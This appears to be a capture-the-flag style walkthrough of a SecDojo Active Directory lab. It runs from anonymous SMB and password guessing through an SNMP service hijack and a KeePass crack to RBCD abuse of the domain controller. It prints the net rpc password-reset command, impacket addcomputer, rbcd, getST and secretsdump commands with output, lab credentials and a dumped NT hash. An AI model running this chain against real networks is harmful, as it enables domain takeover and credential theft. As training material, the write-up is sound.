---
layout: post
title: "nighthawk - SecDojo - Ocean"
date: 2026-10-23
---

## Description

Anonymous SMB and a weak user password give a foothold, SNMP service hijacking gives admin, and a KeePass DB carries you to the DC.

**Nmap scan results**

![](/assets/img/secdojo/ocean/01.webp)

![](/assets/img/secdojo/ocean/02.webp)

## Enumerating SMB shares

![](/assets/img/secdojo/ocean/03.webp)
`.100` allows anonymous SMB — the shares are readable with no credentials at all.

![](/assets/img/secdojo/ocean/04.webp)
The `Users` share leaks a username: **Mark**.

**Guessing `mark`'s password**

![](/assets/img/secdojo/ocean/05.webp)

![](/assets/img/secdojo/ocean/06.webp)
A weak password falls to guessing: low-privileged access to `.100`.

## Initial access

![](/assets/img/secdojo/ocean/07.webp)
`mark` is allowed to RDP to `.100`.

![](/assets/img/secdojo/ocean/08.webp)
Desktop session as a plain user.

## Privilege escalation

![](/assets/img/secdojo/ocean/09.webp)
PowerView's service-permission check shows `mark` can reconfigure the **SNMP** service — a service hijack.

![](/assets/img/secdojo/ocean/10.webp)

![](/assets/img/secdojo/ocean/11.webp)
UAC is enabled, so the elevated prompt asks for credentials; `mark` is a local admin, so his own password satisfies it.

![](/assets/img/secdojo/ocean/12.webp)

**Another way**

![](/assets/img/secdojo/ocean/13.webp)

![](/assets/img/secdojo/ocean/14.webp)

## Lateral movement

![](/assets/img/secdojo/ocean/15.webp)
A KeePass database on the host, downloaded.

![](/assets/img/secdojo/ocean/16.webp)
The `keepass2john` hash goes to hashcat and the master password is `backstreetboys`.

![](/assets/img/secdojo/ocean/17.webp)
Unlocked, the vault holds two more accounts:

```text
SECDOJO\tsilva:8JPmoXL!ds
SECDOJO\backup:NPs1yLXH$
```

## 10.8.0.101 — the DC

![](/assets/img/secdojo/ocean/18.webp)
`backup` opens the `backup` share on the DC.

**Accessing the content**

![](/assets/img/secdojo/ocean/19.webp)
A recursive download dies part-way, so the share is read from an RDP session instead.

![](/assets/img/secdojo/ocean/20.webp)

![](/assets/img/secdojo/ocean/21.webp)

![](/assets/img/secdojo/ocean/22.webp)

![](/assets/img/secdojo/ocean/23.webp)

### BloodHound

![](/assets/img/secdojo/ocean/24.webp)

![](/assets/img/secdojo/ocean/25.webp)
BloodHound gives us ForceChangePassword over `FVidal` — the shortest path from here.

```shell
net rpc password "fvidal" "newP@ssword2026" -U "secdojo.lab"/"tsilva"%'8JPmoXL!ds' -S "10.8.0.101"
```

![](/assets/img/secdojo/ocean/26.webp)
`fvidal` now has a password we know.

![](/assets/img/secdojo/ocean/27.webp)
And `fvidal` has GenericWrite on the DC object `TEMPLE$`, which is enough for RBCD.

### Exploiting GenericWrite → RBCD

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/Secdojo/Ocean]
└─$ impacket-addcomputer -method SAMR -dc-ip 10.8.0.101 -computer-name 'ATTACKERSYSTEM$' -computer-pass 'Summer2026!' 'secdojo.lab/fvidal:newP@ssword2026'

Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account ATTACKERSYSTEM$ with password Summer2026!.

┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/Secdojo/Ocean]
└─$ impacket-rbcd -delegate-from 'ATTACKERSYSTEM$' -delegate-to 'TEMPLE$' -action write -dc-ip 10.8.0.101 'secdojo.lab/fvidal:newP@ssword2026'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Accounts allowed to act on behalf of other identity:
[*]     ATTACKERSYSTEM$   (S-1-5-21-2476019561-3725333264-4293174338-3109)
[*] ATTACKERSYSTEM$ can already impersonate users on TEMPLE$ via S4U2Proxy
[*] Not modifying the delegation rights.
[*] Accounts allowed to act on behalf of other identity:
[*]     ATTACKERSYSTEM$   (S-1-5-21-2476019561-3725333264-4293174338-3109)

┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/Secdojo/Ocean]
└─$ impacket-getST -spn cifs/temple.secdojo.lab -impersonate administrator -dc-ip 10.8.0.101 'secdojo.lab/ATTACKERSYSTEM$:Summer2026!'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in administrator@cifs_temple.secdojo.lab@SECDOJO.LAB.ccache

┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/Secdojo/Ocean]
└─$ KRB5CCNAME=/tmp/administrator@cifs_temple.secdojo.lab@SECDOJO.LAB.ccache

┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/Secdojo/Ocean]
└─$

```

![](/assets/img/secdojo/ocean/28.webp)

```text
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/Secdojo/Ocean]
└─$ export KRB5CCNAME=administrator@cifs_temple.secdojo.lab@SECDOJO.LAB.ccache

┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/Secdojo/Ocean]
└─$ impacket-secretsdump -k -no-pass -target-ip 10.8.0.101 temple.secdojo.lab -just-dc-user Administrator
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0c075d1cf02debb3348fe05cae4e6e2b:::
[*] Cleaning up...

```

![](/assets/img/secdojo/ocean/29.webp)

### Getting DA

![](/assets/img/secdojo/ocean/30.webp)

![](/assets/img/secdojo/ocean/31.webp)

**Just found out another way**

![](/assets/img/secdojo/ocean/32.webp)

![](/assets/img/secdojo/ocean/33.webp)
A second look at BloodHound shows the account also holds DCSync on the domain.

## Takeaways

- Anonymous SMB leaks usernames as reliably as it leaks files.
- A permissive service ACL on SNMP is a straight path to `SYSTEM`.
- KeePass databases on file servers are worth as much as domain admin.
- GenericWrite on the DC object → RBCD → DCSync is a complete chain on its own.
